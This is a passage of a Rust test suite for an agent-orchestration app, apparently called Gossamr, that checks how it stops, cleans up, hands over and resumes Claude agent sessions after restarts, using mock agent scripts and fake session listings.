    rig.svc.move_to_harness().await;
    assert_eq!(rig.get(&going).await.state, RunState::Working, "a stop that failed leaves the run");
    assert!(!rig.fx.core.harness_moved("claude").await.unwrap(), "and the move for the next start");
    rig.cli.with(|s| s.stop_says = Some("No job matching 00000001".into()));
    rig.svc.move_to_harness().await;
    assert_eq!(rig.get(&going).await.failure, Some(crate::domain::RunFailure::Interrupted), "its job is gone: stopped");
    assert!(rig.fx.core.harness_moved("claude").await.unwrap());
}

#[tokio::test]
async fn the_move_stops_an_old_launch_a_quit_cut_before_it_stored_its_session_by_the_session_in_its_worktree() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let cut = rig.set(&rig.fx.core.queue_test_run(rig.spec(1), None).await.unwrap(), |r| r.state = RunState::Launching).await;
    let never_started = rig.set(&rig.fx.core.queue_test_run(rig.spec(2), None).await.unwrap(), |r| r.state = RunState::Launching).await;
    let mut yours = crate::runs::testing::FakeCli::session("1e1e1e1e", &never_started.expected_worktree);
    yours.kind = Some("interactive".into());
    rig.cli.with(|s| s.sessions.extend([crate::runs::testing::FakeCli::session("0c0c0c0c", &cut.expected_worktree), yours]));
    rig.svc.move_to_harness().await;
    assert_eq!(rig.cli.0.lock().unwrap().stops, vec!["0c0c0c0c".to_owned()], "the session in its worktree, never your own");
    let after = rig.get(&cut).await;
    assert_eq!((after.state, after.failure), (RunState::Failed, Some(crate::domain::RunFailure::Interrupted)));
    let never = rig.get(&never_started).await;
    assert_eq!((never.state, never.error.as_deref()), (RunState::Failed, Some("Launch was interrupted")), "with no old agent found, the move fails it");
    assert!(rig.fx.core.harness_moved("claude").await.unwrap());
}

#[tokio::test]
async fn the_move_finds_a_cut_launch_claude_still_lists_at_its_clone_root_by_the_name_the_old_launch_gave_it() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let cut = rig.set(&rig.fx.core.queue_test_run(rig.spec(1), None).await.unwrap(), |r| r.state = RunState::Launching).await;
    let named = |id: &str, name: &str| {
        let mut session = crate::runs::testing::FakeCli::session(id, &cut.spec.clone_path);
        session.name = Some(name.into());
        session
    };
    let its_name = format!("Gossamr: Agent {}", cut.spec.role.as_str());
    rig.cli.with(|s| s.sessions.extend([named("0d0d0d0d", &its_name), named("0e0e0e0e", "Gossamr: CE-9 build")]));
    rig.svc.move_to_harness().await;
    assert_eq!(rig.cli.0.lock().unwrap().stops, vec!["0d0d0d0d".to_owned()], "only the one under its name");
    let after = rig.get(&cut).await;
    assert_eq!((after.state, after.error.as_deref()), (RunState::Failed, Some(INTERRUPTED_UNCLEANABLE)), "stopped as an old agent, and with no session stored Clean up can't remove its worktree");
}

#[tokio::test]
async fn a_held_move_still_fails_a_harness_launch_a_quit_cut_and_closes_its_open() {
    let (_repo, setup) = on_a_bare_repo();
    let mut served = Served::idle();
    served.serve_on(WORKS_LONG, 4, setup);
    let rig = on_harness(&served).await;
    // An old agent whose stop fails holds Claude's move at every start.
    let held = old_path(&rig, 1, RunState::Working).await;
    rig.cli.with(|s| s.stop_fails = true);
    let cut = rig.set(&rig.fx.core.queue_test_run(rig.spec(2), None).await.unwrap(), |r| {
        r.state = RunState::Launching;
        r.launched_at = Some(chrono::Utc::now() - chrono::Duration::seconds(1));
    }).await;
    let open = Op::Open { provider: MOCK.into(), cwd: None, repo: Some("acme/webshop".into()), base: Some("main".into()), branch: Some(cut.spec.name.clone()), locked: false, model: None, login: None, effort: None, permissions: Default::default(), ends_with_client: false, tools: vec![], result_schema: None, agent: None };
    let opened = served.client().await.call(open).await.unwrap();
    rig.svc.move_to_harness().await;
    assert!(!rig.fx.core.harness_moved("claude").await.unwrap());
    assert_eq!(rig.get(&held).await.state, RunState::Working);
    let after = rig.get(&cut).await;
    assert_eq!((after.state, after.error.as_deref()), (RunState::Failed, Some("Launch was interrupted")));
    let row = sessions(&served).await.into_iter().find(|s| s["id"] == opened["session"]).unwrap();
    assert_eq!(row["running"], false, "the open it cut is closed: {row}");
}

#[tokio::test]
async fn the_move_stops_the_session_a_finished_old_run_still_holds_open_once_so_a_removed_login_cant_strand_it() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let done = old_path(&rig, 1, RunState::Done).await;
    let failed = old_path(&rig, 2, RunState::Failed).await;
    let stopped = old_path(&rig, 3, RunState::Stopped).await;
    let cleaned = rig.set(&old_path(&rig, 4, RunState::Done).await, |r| r.worktree_removed_at = Some(chrono::Utc::now())).await;
    let earlier = crate::runs::cli::ShortId::parse("0e0e0e0e").unwrap();
    let left_one = rig.set(&old_path(&rig, 5, RunState::Done).await, |r| {
        r.worktree_removed_at = Some(chrono::Utc::now());
        r.earlier_sessions = vec![crate::domain::EarlierSession { short_id: earlier.clone(), session_id: None, removed: false }];
    }).await;
    // A launch that failed after its session started, which it never stored.
    let unstored = rig.set(&rig.fx.core.queue_test_run(rig.spec(6), None).await.unwrap(), |r| r.state = RunState::Failed).await;
    std::fs::create_dir_all(&unstored.expected_worktree).unwrap();
    std::fs::create_dir_all(&done.expected_worktree).unwrap();
    let listed = |id: &str, cwd: &std::path::Path, state: &str, name: Option<String>| {
        let mut session = crate::runs::testing::FakeCli::session(id, cwd);
        (session.state, session.name) = (Some(state.into()), name);
        session
    };
    let elsewhere = std::path::Path::new("/elsewhere");
    let its_name = format!("Gossamr: Agent {}", unstored.spec.role.as_str());
    rig.cli.with(|s| {
        s.sessions.extend([
            listed("00000001", elsewhere, "done", None),
            listed("00000002", elsewhere, "working", None),
            listed("00000003", elsewhere, "stopped", None),
            listed("00000004", elsewhere, "done", None),
            listed(earlier.as_str(), elsewhere, "done", None),
            listed("0f0f0f0f", &unstored.expected_worktree, "done", Some(its_name)),
            // Yours, in a finished run's worktree, where you went on with its work.
            listed("0a0a0a0a", &done.expected_worktree, "working", Some("my own".into())),
        ])
    });
    rig.svc.move_to_harness().await;
    let (mut stops, listings) = {
        let s = rig.cli.0.lock().unwrap();
        (s.stops.clone(), s.listings)
    };
    stops.sort();
    assert_eq!(stops, ["00000001", "00000002", "0e0e0e0e", "0f0f0f0f"], "never one already stopped, one Clean up dealt with, or yours");
    assert_eq!(listings, 1, "one listing for each login");
    assert_eq!(rig.get(&done).await.state, RunState::Done, "it keeps its state");
    assert!(rig.fx.core.harness_moved("claude-finished").await.unwrap());
    rig.svc.move_to_harness().await;
    assert_eq!(rig.cli.0.lock().unwrap().stops.len(), 4, "once");
    let _ = (failed, stopped, cleaned, left_one);
}

#[tokio::test]
async fn a_cut_launch_claude_cant_list_keeps_the_move_and_the_sweep_leaves_it_for_the_next_start() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let cut = rig.set(&rig.fx.core.queue_test_run(rig.spec(1), None).await.unwrap(), |r| r.state = RunState::Launching).await;
    rig.cli.with(|s| s.list_fails = true);
    rig.svc.move_to_harness().await;
    assert!(!rig.fx.core.harness_moved("claude").await.unwrap(), "passed over, so not done");
    rig.svc.sweep_harness().await;
    assert_eq!(rig.get(&cut).await.state, RunState::Launching, "not failed while its old agent may still be going");
}

/// A toolchain source whose logins can't be read now, as when the shell's environment couldn't be captured at start.
struct Unreadable;

#[async_trait::async_trait]
impl crate::runs::toolchain::ToolchainSource for Unreadable {
    async fn get(&self) -> std::result::Result<crate::runs::toolchain::Toolchain, crate::runs::toolchain::ToolchainError> {
        Err(crate::runs::toolchain::ToolchainError::NoEnvironment("the shell took too long".into()))
    }

    async fn for_instance(&self, _id: &str) -> std::result::Result<crate::runs::toolchain::Toolchain, crate::runs::toolchain::ToolchainError> {
        self.get().await
    }

    async fn observe_instance(&self, _id: &str) -> std::result::Result<crate::runs::toolchain::Toolchain, crate::runs::toolchain::ToolchainError> {
        self.get().await
    }
}

#[tokio::test]
async fn the_move_leaves_a_run_whose_login_cant_be_read_now_going_for_the_next_start() {
    let served = Served::new(WORKS_LONG, 4);
    let tune = |mut svc: RunService| {
        svc.tools = Arc::new(Unreadable);
        svc
    };
    let rig = on_harness_tuned(&served, "mock", 6, CATCH_UP_TAKES_UP_TO, std::time::Duration::ZERO, tune).await;
    let going = old_path(&rig, 1, RunState::Working).await;
    rig.svc.move_to_harness().await;
    let after = rig.get(&going).await;
    assert_eq!((after.state, after.failure), (RunState::Working, None), "its agent may still be going");
    assert!(!rig.fx.core.harness_moved("claude").await.unwrap());
}

#[tokio::test]
async fn a_run_the_move_stopped_while_it_waited_on_your_answer_wakes_pip_once() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let asking = old_path(&rig, 1, RunState::NeedsAnswer).await;
    let asking = rig.set(&asking, |r| r.needs = Some("Which database?".into())).await;
    let working = old_path(&rig, 2, RunState::Working).await;
    rig.svc.move_to_harness().await;
    let told: Vec<(String, crate::runs::tracker::Attention)> = rig.notices.0.lock().unwrap().iter().map(|(id, why, _)| (id.clone(), *why)).collect();
    assert_eq!(told, vec![(asking.id.clone(), crate::runs::tracker::Attention::Failed)], "only the one that waited on you: {told:?} ({})", working.id);
}

#[tokio::test]
async fn a_run_taken_back_takes_your_message_while_it_still_reads_stopped_from_its_hand_over() {
    let served = Served::new(TWO_TURNS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.call(Op::HandOver { session: done.harness_session.clone().unwrap() }).await.unwrap();
    until_detail(&rig, &run, crate::runs::consumer::HANDED_OVER).await;
    // As a run reads that Terminal had stopped: a send to a stopped run is refused but for a take back.
    rig.set(&run, |r| r.state = RunState::Stopped).await;
    rig.svc.answer_took_back(&run.id, "Carry on.", true).await.unwrap();
    until_detail(&rig, &run, "Back again.").await;
}

#[tokio::test]
async fn a_clean_up_refused_for_the_clones_own_settings_says_how_to_remove_them_as_the_clone_note_does() {
    let fx = fixture_watching(&["acme/webshop"]).await;
    let (_repo, setup, git) = bare_repo_at(Some(fx.home.canonicalize().unwrap()));
    let mut served = Served::idle();
    served.serve_as(FINISHES, 4, setup, "claude");
    let rig = on_harness_sharing(fx, &served, &git).await;
    std::fs::remove_dir_all(&rig.clone).unwrap();
    git.run(rig.clone.parent().unwrap(), &["clone", "--quiet", "https://github.com/acme/webshop.git", "webshop"]);
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Done).await;
    // As an agent's `git config` in its worktree writes the clone's shared config.
    git.run(&rig.clone, &["config", "commit.gpgsign", "false"]);
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    let way_out = crate::runs::service::fresh::clone_settings_way_out(&message, &rig.clone).expect("the reason is the clone's settings");
    assert!(message.ends_with(&way_out), "{message}");
    assert!(way_out.contains("config --unset-all commit.gpgsign"), "{way_out}");
}

/// Closes the run's session as another client's Stop would, and waits until the app reads it closed.
async fn closed_elsewhere(rig: &Rig, served: &Served, run: &Run) -> String {
    let session = rig.get(run).await.harness_session.unwrap();
    served.client().await.call(Op::Close { session: session.clone() }).await.unwrap();
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .unwrap();
    session
}

#[tokio::test]
async fn attach_on_a_session_terminal_could_not_resume_is_refused_before_terminal_opens_and_clean_up_then_goes_ahead() {
    let (_repo, served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    closed_elsewhere(&rig, &served, &run).await;
    std::fs::remove_dir_all(git.worktree(&done.spec.name)).unwrap();
    let refused = rig.svc.attach(&run.id).await.unwrap_err().to_string();
    assert!(refused.contains("is not handed over") && refused.contains("worktree is gone"), "the harness's answer, not the app's remembered id: {refused}");
    assert!(rig.opened.0.lock().unwrap().is_empty(), "Terminal did not open");
    assert!(!rig.get(&run).await.handed_over);
    assert_eq!(rig.svc.cleanup(&run.id).await.unwrap(), crate::runs::cleanup::Cleanup::Removed);
}

#[tokio::test]
async fn a_handed_over_run_whose_worktree_you_removed_is_cleaned_up_as_the_refusal_says() {
    let (_repo, _served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    rig.svc.attach(&run.id).await.unwrap();
    let handed = until_detail(&rig, &run, crate::runs::consumer::HANDED_OVER).await;
    assert_eq!(rig.svc.cleanup(&run.id).await.unwrap_err().to_string(), crate::runs::cleanup::HANDED_OVER_CLEANUP);
    assert!(crate::runs::cleanup::HANDED_OVER_CLEANUP.contains("Resume here"), "it names the button");
    // What it says: remove the worktree yourself, then Clean up.
    std::fs::remove_dir_all(git.worktree(&done.spec.name)).unwrap();
    assert!(crate::runs::cleanup::cleanable(&rig.get(&run).await), "Clean up is offered again");
    assert_eq!(rig.svc.cleanup(&run.id).await.unwrap(), crate::runs::cleanup::Cleanup::Removed, "{:?}", handed.last_detail);
    assert!(git.run_ok(&rig.clone, &["branch", "--list", &done.spec.name]).trim().is_empty(), "the branch goes too");
}

#[tokio::test]
async fn attach_on_a_run_waiting_on_you_says_so_and_what_to_do() {
    let served = Served::new(ASKS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::NeedsAnswer).await;
    assert_eq!(rig.svc.attach(&run.id).await.unwrap_err().to_string(), HAND_OVER_WAITING);
}

#[tokio::test]
async fn clean_up_of_a_run_whose_branch_the_app_does_not_know_yet_asks_the_harness_for_it_before_closing() {
    let (_repo, _served, git, rig) = shared(TWO_TURNS).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let worktree = git.worktree(&done.spec.name);
    std::fs::write(worktree.join("FIX"), "fixed\n").unwrap();
    git.run(&worktree, &["add", "FIX"]);
    git.run(&worktree, &["commit", "--quiet", "-m", "the fix"]);
    // As if the open's listing had failed: the app has no branch for it yet.
    rig.set(&run, |r| r.branch = None).await;
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert!(message.starts_with("Nothing was removed"), "the check ran on the harness's branch: {message}");
    let session = done.harness_session.unwrap();
    assert!(!rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed, "and the agent was left running");
}

#[tokio::test]
async fn a_take_back_the_harness_refuses_leaves_no_mark_that_the_run_is_starting() {
    let served = Served::new(FINISHES, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.unwrap();
    // Never handed over, so the harness refuses the take back.
    assert!(rig.svc.harness.as_ref().unwrap().link.take_back(&session).await.is_err());
    assert!(!rig.fx.core.session_run(&session).await.unwrap().unwrap().1.taken_back, "the mark set before the call is taken off");
}

#[tokio::test]
async fn the_move_marks_a_run_whose_login_cannot_be_read_interrupted_without_a_stop_so_it_can_finish() {
    let served = Served::new(WORKS_LONG, 4);
    let rig = on_harness(&served).await;
    let going = old_path(&rig, 1, RunState::Working).await;
    rig.set(&going, |r| r.runs_on = Some(crate::model_choice::ModelChoice { instance_id: "claude-removed".into(), model: "default".into(), effort: None })).await;
    rig.svc.move_to_harness().await;
    let after = rig.get(&going).await;
    assert_eq!((after.state, after.failure), (RunState::Failed, Some(crate::domain::RunFailure::Interrupted)));
    assert!(rig.cli.0.lock().unwrap().stops.is_empty(), "nothing could stop it");
    assert!(rig.fx.core.harness_moved("claude").await.unwrap(), "and the move is done");
}

#[tokio::test]
async fn clean_up_waits_for_a_message_that_holds_the_launch_lock_before_it_stops_the_agent() {
    let (_repo, _served, _git, rig) = shared(FINISHES).await;
    // Its session must stay open past the wait below, which is longer than a finished run's rest before its close.
    rig.svc.harness.as_ref().unwrap().link.rest_after(None);
    let rig = Arc::new(rig);
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.unwrap();
    // As a message being sent holds it.
    let held = rig.svc.launching.clone().lock_owned().await;
    let cleaning = tokio::spawn({
        let (rig, id) = (rig.clone(), run.id.clone());
        async move { rig.svc.cleanup(&id).await }
    });
    // A clean-up takes about a second here: one that has not finished after three waits for the lock.
    tokio::time::sleep(std::time::Duration::from_secs(3)).await;
    assert!(!cleaning.is_finished(), "Clean up waits while the message holds the lock");
    assert!(!rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed, "nothing is stopped while the message holds the lock");
    drop(held);
    assert_eq!(cleaning.await.unwrap().unwrap(), crate::runs::cleanup::Cleanup::Removed);
}

#[tokio::test]
async fn a_take_back_the_harness_took_whose_follow_failed_leaves_the_run_taken_back_and_followed_at_the_next_connect() {
    let served = Served::new(TWO_TURNS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.unwrap();
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.call(Op::HandOver { session: session.clone() }).await.unwrap();
    until_detail(&rig, &run, crate::runs::consumer::HANDED_OVER).await;
    link.fail_follows(1);
    assert!(link.take_back(&session).await.is_err(), "the follow failed");
    let after = rig.get(&run).await;
    assert!(!after.handed_over, "the harness took it back, so the app reads it so");
    assert!(rig.fx.core.followed_sessions().await.unwrap().iter().any(|(followed, _)| *followed == session), "and a connect follows it again");
}

const ONE_TURN: &str = r#"{"prompt": null}
{"say": "First."}
{"end": "done"}"#;

#[tokio::test]
async fn a_take_back_whose_session_ends_before_the_call_returns_is_not_left_starting() {
    let served = Served::new(ONE_TURN, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.unwrap();
    let link = &rig.svc.harness.as_ref().unwrap().link;
    // The agent ends after its one turn; handed over closed, then taken back, it ends again at once.
    let mut applied = link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .unwrap();
    link.call(Op::HandOver { session: session.clone() }).await.unwrap();
    link.take_back(&session).await.unwrap();
    let ended = tokio::time::timeout(WAIT, async {
        loop {
            let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
            if follow.closed {
                return follow;
            }
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("its new start ended");
    assert!(!ended.taken_back, "the mark set before the call is cleared by the end the call's watch applied");
}

const FINISHES_THEN_WORKS_LONG: &str = r#"{"prompt": null}
{"say": "Looking at the cart."}
{"end": "done"}
{"prompt": null}
{"say": "Back again."}
{"sleep": 600000}
{"end": "done"}"#;

#[tokio::test]
async fn clean_up_leaves_a_run_a_message_set_working_while_clean_up_waited_for_the_lock() {
    let (_repo, _served, git, rig) = shared(FINISHES_THEN_WORKS_LONG).await;
    let rig = Arc::new(rig);
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    // The lock is fair: the message takes it first, and Clean up, which waited behind it, reads what the message did.
    let held = rig.svc.launching.clone().lock_owned().await;
    let messaging = tokio::spawn({
        let (rig, id) = (rig.clone(), run.id.clone());
        async move { rig.svc.message_agent(&id, "Make it darker.", crate::domain::Actor::Person).await }
    });
    tokio::time::sleep(std::time::Duration::from_millis(200)).await;
    let cleaning = tokio::spawn({
        let (rig, id) = (rig.clone(), run.id.clone());
        async move { rig.svc.cleanup(&id).await }
    });
    tokio::time::sleep(std::time::Duration::from_millis(200)).await;
    drop(held);
    messaging.await.unwrap().unwrap();
    let crate::runs::cleanup::Cleanup::Refused { message } = cleaning.await.unwrap().unwrap() else { panic!("refused") };
    assert_eq!(message, WORKING_AGAIN);
    let back = until_detail(&rig, &run, "Back again.").await;
    assert_eq!(back.state, RunState::Working, "the agent was left running");
    assert!(back.worktree_removed_at.is_none() && git.worktree(&done.spec.name).is_dir());
}

#[tokio::test]
async fn clean_up_leaves_a_run_whose_session_the_harness_has_more_of_than_the_app_has_read() {
    let (_repo, _served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.clone().unwrap();
    // As the app reads it before it has applied the harness's last event.
    rig.fx.core.apply_session(&session, |_, follow| {
        follow.seq -= 1;
        Vec::new()
    }).await.unwrap();
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert_eq!(message, WORKING_AGAIN);
    assert!(!rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed, "the agent was left running");
    assert!(git.worktree(&done.spec.name).is_dir());
}

#[tokio::test]
async fn clean_up_of_a_run_with_changes_not_committed_is_refused_before_its_agent_is_stopped() {
    let (_repo, _served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    std::fs::write(done.expected_worktree.join("draft.txt"), "not yet").unwrap();
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert_eq!(message, "Nothing was removed: the worktree has changes that are not committed");
    assert!(!rig.fx.core.session_run(&done.harness_session.unwrap()).await.unwrap().unwrap().1.closed, "the agent was not stopped");
    assert!(git.worktree(&done.spec.name).is_dir());
}

#[tokio::test]
async fn clean_up_that_cannot_ask_git_leaves_the_agent_running_and_says_so() {
    let (_repo, _served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    // A clone outside the work folder is one git is not asked about.
    let elsewhere = tempfile::tempdir().unwrap();
    rig.set(&done, |r| r.spec.clone_path = elsewhere.path().join("webshop")).await;
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert!(message.starts_with(&format!("{UNCHECKED}: ")) && message.ends_with("Try again in a moment."), "{message}");
    assert!(!rig.fx.core.session_run(&done.harness_session.unwrap()).await.unwrap().unwrap().1.closed, "the agent was left running");
    assert!(git.worktree(&done.spec.name).is_dir());
}

#[tokio::test]
async fn clean_up_of_a_closed_session_the_harness_refuses_says_why_in_a_sentence_and_how_to_remove_the_setting() {
    let (_repo, _served, git, rig) = shared(FINISHES).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.clone().unwrap();
    let link = rig.svc.harness.as_ref().unwrap().link.clone();
    let mut applied = link.applied();
    link.stop(&session).await.unwrap();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the session closed");
    git.run(&done.spec.clone_path, &["config", "commit.gpgsign", "false"]);
    let crate::runs::cleanup::Cleanup::Refused { message } = rig.svc.cleanup(&run.id).await.unwrap() else { panic!("refused") };
    assert!(!message.to_lowercase().starts_with("refused") && message.starts_with(char::is_uppercase), "the harness's kind is taken off: {message}");
    assert!(message.contains("(commit.gpgsign)"), "{message}");
    let way_out = format!(". Remove it with `git -C {} config --unset-all commit.gpgsign`.", crate::runs::shell::quote(&done.spec.clone_path.display().to_string()));
    assert!(message.ends_with(&way_out) && !message.contains("..") && !message.contains("To clear them") && message.matches("Remove it with").count() == 1, "one way out: {message}");
    assert!(git.worktree(&done.spec.name).is_dir());
}

/// A long build a shutdown can cut, and a long turn after it for a resume to start, since the mock skips the turn it
/// cut. That turn does not end, so an end that resets the count of carry-ons does not come.
const BUILDS_ON: &str = r#"{"prompt": null}
{"say": "Starting a long build."}
{"sleep": 600000}
{"end": "done"}
{"prompt": null}
{"say": "Back on the build."}
{"sleep": 600000}
{"end": "done"}
{"prompt": null}"#;

/// A run whose long turn a harness shutdown cut, read as cut once the harness serves again.
async fn cut_by_a_shutdown(served: &mut Served) -> (Rig, Run, String) {
    let rig = on_harness(served).await;
    cut_on(rig, served).await
}

async fn cut_on(rig: Rig, served: &mut Served) -> (Rig, Run, String) {
    let run = rig.launched(1).await;
    until_detail(&rig, &run, "Starting a long build.").await;
    served.shut_down().await;
    served.serve_again(4).await;
    let cut = until_detail(&rig, &run, crate::runs::consumer::CUT).await;
    let session = cut.harness_session.clone().unwrap();
    (rig, cut, session)
}

/// The run once its session resumed and the message was sent: in a turn, or done with it.
async fn until_resumed(rig: &Rig, run: &Run) -> Run {
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    let resumed = tokio::time::timeout(WAIT, async {
        loop {
            let rows = rig.fx.core.run_events(&run.id).await.unwrap();
            let now = rig.get(run).await;
            if rows.iter().any(|e| e.text == "Resumed") && rows.iter().any(|e| e.text == "Message sent") && matches!(now.state, RunState::Working | RunState::Done) {
                return now;
            }
            applied.changed().await.unwrap();
        }
    })
    .await;
    match resumed {
        Ok(run) => run,
        Err(_) => {
            let rows: Vec<String> = rig.fx.core.run_events(&run.id).await.unwrap().into_iter().map(|e| e.text).collect();
            panic!("the run did not resume, it is {:?}: {rows:?}", rig.get(run).await.state)
        }
    }
}

/// `text` as it reaches the agent when you send it.
pub(super) fn from_you(text: &str) -> String {
    crate::runs::answer::labelled(crate::runs::answer::Source::Person, text)
}

/// `text` as it reaches the agent when Pip sends it.
pub(super) fn from_pip(text: &str) -> String {
    crate::runs::answer::labelled(crate::runs::answer::Source::Pip, text)
}

/// Gossamr's own `text` as it reaches the agent, such as what a wave's Resume sends.
pub(super) fn from_gossamr(text: &str) -> String {
    crate::runs::answer::labelled(crate::runs::answer::Source::Gossamr, text)
}

/// Whether `text` reached the session's agent as a prompt.
async fn prompted(served: &Served, session: &str, text: &str) -> bool {
    let mut client = served.client().await;
    let events: Vec<Event> = serde_json::from_value(client.call(Op::Events { session: session.to_owned(), after: 0 }).await.unwrap()["events"].clone()).unwrap();
    events.iter().any(|e| e.body == Body::Prompted { text: text.into() })
}

#[tokio::test]
async fn a_message_to_a_cut_run_resumes_its_session_with_the_message_and_starts_the_carry_ons_again() {
    let mut served = Served::new(BUILDS_ON, 4);
    let (rig, run, session) = cut_by_a_shutdown(&mut served).await;
    rig.fx.core.apply_session(&session, |_, f| {
        f.carry_ons = 2;
        Vec::new()
    }).await.unwrap();
    let (_, delivery) = rig.svc.message_agent(&run.id, "Go on with the build.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    until_resumed(&rig, &run).await;
    assert!(prompted(&served, &session, &from_you("Go on with the build.")).await, "the message is the resumed session's prompt");
    assert_eq!(rig.fx.core.session_run(&session).await.unwrap().unwrap().1.carry_ons, 0);
    let shown: Vec<Option<String>> = rig.fx.core.run_events(&run.id).await.unwrap().into_iter().filter(|e| e.text == "Message sent").map(|e| e.detail).collect();
    assert_eq!(shown, [Some("Go on with the build.".to_owned())], "the timeline shows your words as you wrote them, without the agent's label");
}

#[tokio::test]
async fn a_run_failed_after_three_carry_ons_takes_the_message_its_text_asks_for() {
    let mut served = Served::new(BUILDS_ON, 4);
    let (rig, run, session) = cut_by_a_shutdown(&mut served).await;
    // As the fold leaves it when the cut after the third carry-on closes.
    rig.fx.core.apply_session(&session, |run, f| {
        f.carry_ons = CARRY_ONS;
        run.state = RunState::Failed;
        run.error = Some(crate::runs::consumer::CUT_AGAIN.into());
        Vec::new()
    }).await.unwrap();
    assert!(crate::runs::consumer::CUT_AGAIN.contains("Message the agent to start it again"));
    let (_, delivery) = rig.svc.message_agent(&run.id, "Start again.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    let working = until_resumed(&rig, &run).await;
    assert_eq!((working.error, working.failure), (None, None));
    assert!(prompted(&served, &session, &from_you("Start again.")).await);
}

#[tokio::test]
async fn a_message_that_finds_the_agent_lost_starts_it_again_as_the_run_then_says() {
    let mut served = Served::new(BUILDS_ON, 4);
    let (rig, run, session) = cut_by_a_shutdown(&mut served).await;
    // As if the harness had died with no shutdown: the app still reads the turn, and the harness has none.
    rig.fx.core.apply_session(&session, |run, f| {
        (f.closed, f.in_turn, f.cut) = (false, true, None);
        run.state = RunState::Working;
        run.ended_at = None;
        Vec::new()
    }).await.unwrap();
    assert!(crate::runs::consumer::AGENT_LOST.contains("Message the agent to start it again"));
    let (_, delivery) = rig.svc.message_agent(&run.id, "Pick it up.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    assert!(rig.fx.core.run_events(&run.id).await.unwrap().iter().any(|e| e.text == crate::runs::consumer::AGENT_LOST), "the timeline says it was lost");
    until_resumed(&rig, &run).await;
    assert!(prompted(&served, &session, &from_you("Pick it up.")).await);
}

#[tokio::test]
async fn a_run_you_stopped_or_a_crash_failed_is_not_resumed_by_a_message() {
    let mut served = Served::new(BUILDS_ON, 4);
    let (rig, run, session) = cut_by_a_shutdown(&mut served).await;
    // Stopped by you (even with a cut before it), failed by a crash, and stopped by another client's Stop.
    let cut = Some(crate::runs::consumer::CUT.to_owned());
    for (ended, cut, state) in [(true, cut, RunState::Stopped), (false, None, RunState::Failed), (false, None, RunState::Stopped)] {
        rig.fx.core.apply_session(&session, |run, f| {
            (f.ended, f.cut) = (ended, cut.clone());
            run.state = state;
            Vec::new()
        }).await.unwrap();
        let refused = rig.svc.message_agent(&run.id, "Go on.", crate::domain::Actor::Person).await.unwrap_err();
        assert!(refused.to_string().contains("so it takes no message"), "{state:?} {ended}: {refused}");
    }
    assert!(!prompted(&served, &session, "Go on.").await, "the app did not resume it");
}

/// The Carry on message the page sends a run a usage limit stopped; `CARRY_ON` in src/workspace/failureHelp.ts.
const LIMIT_CARRY_ON: &str = "Your last turn stopped at the usage limit. Carry on from where you stopped.";

